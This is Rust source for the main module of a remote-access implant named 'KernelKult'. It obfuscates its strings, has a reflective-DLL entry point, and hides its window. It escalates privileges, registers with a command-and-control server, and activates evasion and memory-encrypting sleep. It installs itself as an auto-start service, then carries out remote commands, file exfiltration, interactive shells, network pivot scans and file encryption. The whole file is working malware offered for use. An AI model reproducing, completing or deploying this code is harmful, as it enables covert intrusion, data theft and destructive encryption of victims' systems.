#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod config;
mod crypto;
mod comms;
mod executor;
pub mod modules;
mod privs;
mod uac;
pub mod evasion;

use comms::C2Client;
use rand::Rng;
use std::thread;
use std::time::Duration;
use log::{info, error, warn};
use simplelog::*;
use std::fs::File;

#[cfg(windows)]
use windows_service::{
    define_windows_service,
    service::{
        ServiceControl, ServiceStatus, ServiceType,
    },
    service_control_handler::{self, ServiceControlHandlerResult},
    service_dispatcher,
};

#[cfg(windows)]
define_windows_service!(ffi_service_main, windows_service_main);

pub fn main() {
    run_agent_internal();
}

#[no_mangle]
pub extern "system" fn RunAgent(_param: *mut std::ffi::c_void) -> u32 {
    run_agent_internal();
    0
}

#[cfg(windows)]
#[no_mangle]
pub extern "system" fn DllMain(_h_inst: *mut std::ffi::c_void, _reason: u32, _reserved: *mut std::ffi::c_void) -> i32 {
    // DllMain should do as little as possible to avoid loader locks.
    // Our reflective loader will call RunAgent separately.
    1
}

#[cfg(windows)]
pub(crate) fn trace(msg: &str) {
    // Release-compatible trace Ritual for diagnostics
    use std::fs::OpenOptions;
    use std::io::Write;
    let trace_path = "C:\\Users\\Public\\kult_trace.txt";
    if let Ok(mut file) = OpenOptions::new().create(true).append(true).open(trace_path) {
        let timestamp = chrono::Local::now().format("%Y-%m-%d %H:%M:%S");
        let _ = writeln!(file, "[{}] [AGENT] {}", timestamp, msg);
    }
}

#[cfg(not(windows))]
pub(crate) fn trace(msg: &str) {
    info!("{}", msg);
}

fn run_agent_internal() {
    trace("run_agent_internal started");

    // Ghost Mode: No disk logging - all logging is suppressed in release builds
    #[cfg(debug_assertions)]
    {
        if let Ok(file) = File::create("agent_debug.log") {
            let _ = WriteLogger::init(LevelFilter::Info, Config::default(), file);
        }
    }

    info!("--- Agent Started (Ghost Mode) ---");

    #[cfg(windows)]
    {
        let args: Vec<String> = std::env::args().collect();
        if args.len() > 1 {
            match args[1].as_str() {
                "--install" => {
                    install_service();
                    return;
                }
                "--uninstall" => {
                    uninstall_service();
                    return;
                }
                _ => {}
            }
        }

        // FIX #1: Only attempt service dispatcher if parent is services.exe
        // This avoids the ~30s blocking timeout when double-clicked by user.
        if is_launched_as_service() {
            // Leak the String to get a &'static str for the SCM (FIX #5)
            let svc_name: &'static str = Box::leak(
                crate::xor_str!("KernelKult", 0x33).decrypt(0x33).into_boxed_str()
            );
            if let Err(_e) = service_dispatcher::start(svc_name, ffi_service_main) {
                run_agent();
            }
        } else {
            run_agent();
        }
    }

    #[cfg(not(windows))]
    run_agent();
}

/// Returns false — service mode is only for explicit --install invocations.
/// We skip service_dispatcher::start() entirely when double-clicked to avoid
/// the ~30s SCM connection timeout that causes the loading cursor hang.
#[cfg(windows)]
fn is_launched_as_service() -> bool {
    // Robust and stealthy way to detect service context in Windows:
    // Session 0 (Services) always sets SESSIONNAME to "Services"
    std::env::var("SESSIONNAME")
        .map(|s| s.to_uppercase() == "SERVICES")
        .unwrap_or(false)
}

#[cfg(windows)]
fn windows_service_main(_arguments: Vec<std::ffi::OsString>) {
    let event_handler = move |control_event| -> ServiceControlHandlerResult {
        match control_event {
            ServiceControl::Stop => {
                // Fix #6: Service trace only in debug builds
                #[cfg(debug_assertions)]
                {
                    let _ = std::fs::OpenOptions::new().create(true).append(true)
                        .open("C:\\Users\\Public\\kult_trace.txt")
                        .and_then(|mut f| std::io::Write::write_all(&mut f, b"[SERVICE] Stop Received\n"));
                }
                ServiceControlHandlerResult::NoError
            },
            ServiceControl::Interrogate => ServiceControlHandlerResult::NoError,
            _ => ServiceControlHandlerResult::NotImplemented,
        }
    };

    let svc_name: &'static str = Box::leak(
        crate::xor_str!("KernelKult", 0x33).decrypt(0x33).into_boxed_str()
    );
    let status_handle = match service_control_handler::register(svc_name, event_handler) {
        Ok(h) => h,
        Err(_) => return,
    };

    let _ = status_handle.set_service_status(ServiceStatus {
        service_type: ServiceType::OWN_PROCESS,
        current_state: windows_service::service::ServiceState::Running,
        controls_accepted: windows_service::service::ServiceControlAccept::STOP,
        exit_code: windows_service::service::ServiceExitCode::Win32(0),
        checkpoint: 0,
        wait_hint: Duration::default(),
        process_id: None,
    });

    run_agent();

    let _ = status_handle.set_service_status(ServiceStatus {
        service_type: ServiceType::OWN_PROCESS,
        current_state: windows_service::service::ServiceState::Stopped,
        controls_accepted: windows_service::service::ServiceControlAccept::empty(),
        exit_code: windows_service::service::ServiceExitCode::Win32(0),
        checkpoint: 0,
        wait_hint: Duration::default(),
        process_id: None,
    });
}

fn run_agent() {
    // Enable all available privileges if running high integrity
    privs::enable_all_privileges();

    // Gather system information
    let os_name = std::env::consts::OS.to_string();
    let host = executor::native_hostname();

    // Generate unique agent ID
    let agent_id = format!(
        "KK-{}-{:04X}",
        host.chars()
            .filter(|c| c.is_alphanumeric())
            .take(8)
            .collect::<String>()
            .to_uppercase(),
        rand::thread_rng().gen::<u16>()
    );

    trace(&format!("Agent ID: {}, OS: {}, Host: {}", agent_id, os_name, host));

    let mut c2_url = config::C2_URL.to_string();
    if c2_url.contains("{{") {
        warn!("C2_URL placeholder not replaced. Falling back to localhost.");
        c2_url = "http://localhost:9000".to_string();
    }
    // Normalize: remove trailing slash
    c2_url = c2_url.trim_end_matches('/').to_string();
    trace(&format!("Working C2 URL: {}", c2_url));

    let integrity = privs::get_integrity_level();
    let client = C2Client::with_url(&c2_url);

    // FIX #3: Registration loop with max retries + exponential backoff
    let max_retries = 20;
    let mut retry_count = 0;
    loop {
        trace(&format!("[*] Attempting registration {}/{}...", retry_count + 1, max_retries));
        match client.register(&agent_id, &os_name, &host, &integrity) {
            Ok(resp) => {
                let msg = format!("[+] Registered with C2: {} (status: {})", resp.agent_id, resp.status);
                info!("{}", msg);
                trace(&msg);
                break;
            }
            Err(e) => {
                retry_count += 1;
                let err_msg = format!("[!] Registration failed (Attempt {}): {}", retry_count, e);
                error!("{}", err_msg);
                trace(&err_msg);

                if retry_count >= max_retries {
                    // After max retries, switch to long-sleep background mode
                    let wait_msg = format!("[!] Max retries reached. Sleeping for 300s before next cycle.");
                    warn!("{}", wait_msg);
                    trace(wait_msg.as_str());
                    thread::sleep(Duration::from_secs(300));
                    retry_count = 0; 
                } else {
                    let backoff = std::cmp::min(10 * (1u64 << retry_count.min(5)), 300);
                    let sleep_msg = format!("[*] Retrying in {}s...", backoff);
                    trace(sleep_msg.as_str());
                    thread::sleep(Duration::from_secs(backoff));
                }
            }
        }
    }

    // LAYER 4: Deploy Stealth AFTER successful registration
    trace("[SPECTER] Deploying stealth layers...");
    evasion::execute_stealth();
    trace("[SPECTER] Stealth layers active.");

    // Drive encryption key
    let enc_key = if config::ENCRYPTION_KEY.starts_with("{{") {
        trace("[!] FATAL: Encryption key placeholder not replaced by builder. Aborting.");
        std::process::exit(1);
    } else {
        match crypto::hex_to_key(config::ENCRYPTION_KEY) {
            Ok(k) => k,
            Err(e) => {
                trace(&format!("[!] FATAL: Encryption key is malformed: {}. Aborting.", e));
                std::process::exit(1);
            }
        }
    };

    trace("[+] Environment prepared. Entering check-in loop.");

    // Main check-in loop with deferred persistence and sleep obfuscation
    let mut checkin_count: u32 = 0;
    
    loop {
        // Task #36: Aggressive initial rhythm (1-5s) for the first 50 check-ins approx 5 mins
        // This ensures shell rituals are picked up instantly during user interaction.
        let jitter = if checkin_count < 50 {
            rand::thread_rng().gen_range(1..=5)
        } else {
            rand::thread_rng().gen_range(config::CHECKIN_MIN_SECS..=config::CHECKIN_MAX_SECS)
        };

        match client.checkin(&agent_id) {
            Ok(commands) => {
                checkin_count += 1;
                for cmd in commands {
                    match cmd.cmd_type.as_str() {
                        "exec" => {
                            let output = executor::exec_command(&client, &agent_id, &cmd.args);
                            let _ = client.shell_put_output(&agent_id, &output);
                        }
                        "exfil" => {
                            executor::exfil_file(&client, &agent_id, &cmd.args);
                        }
                        "shell" => {
                            trace("[+] Entering Interactive Shell session...");
                            executor::shell_session(&client, &agent_id, &enc_key);
                        }
                        "pivot_scan" => {
                            let results = executor::pivot_scan(&cmd.args);
                            let output = results.join("\n");
                            let _ = client.shell_put_output(&agent_id, &format!("[PIVOT RESULTS]\n{}\n", output));
                        }
                        "crypt" => {
                            executor::ex_crypt_file(&client, &agent_id, &cmd.args, &enc_key);
                        }
                        _ => {
                            warn!("[?] Unknown command type: {}", cmd.cmd_type);
                        }
                    }
                }
            }
            Err(e) => {
                let err_msg = format!("[!] Checkin failed: {}", e);
                error!("{}", err_msg);
                trace(&err_msg);
            }
        }

        // Sleep obfuscation: encrypt memory during idle
        #[cfg(windows)]
        unsafe { evasion::sleep::r_op_sleep(jitter as u32 * 1000); }
        #[cfg(not(windows))]
        thread::sleep(Duration::from_secs(jitter));
    }
}

#[cfg(windows)]
fn install_service() {
    if let Ok(exe_path) = std::env::current_exe() {
        let path_str = exe_path.to_string_lossy();
        let svc_name = crate::xor_str!("KernelKult", 0x33).decrypt(0x33);
        let disp_name = crate::xor_str!("KernelKult Core Service", 0x55).decrypt(0x55);
        
        let _ = std::process::Command::new("sc")
            .args(&[
                "create",
                &svc_name,
                "binPath=",
                &path_str,
                "start=",
                "auto",
                "displayName=",
                &disp_name
            ])
            .output();
        info!("Service install attempted.");
    }
}

#[cfg(windows)]
fn uninstall_service() {
    let svc_name = crate::xor_str!("KernelKult", 0x33).decrypt(0x33);
    let _ = std::process::Command::new("sc")
        .args(&["delete", &svc_name])
        .output();
    info!("Service uninstall attempted.");
}
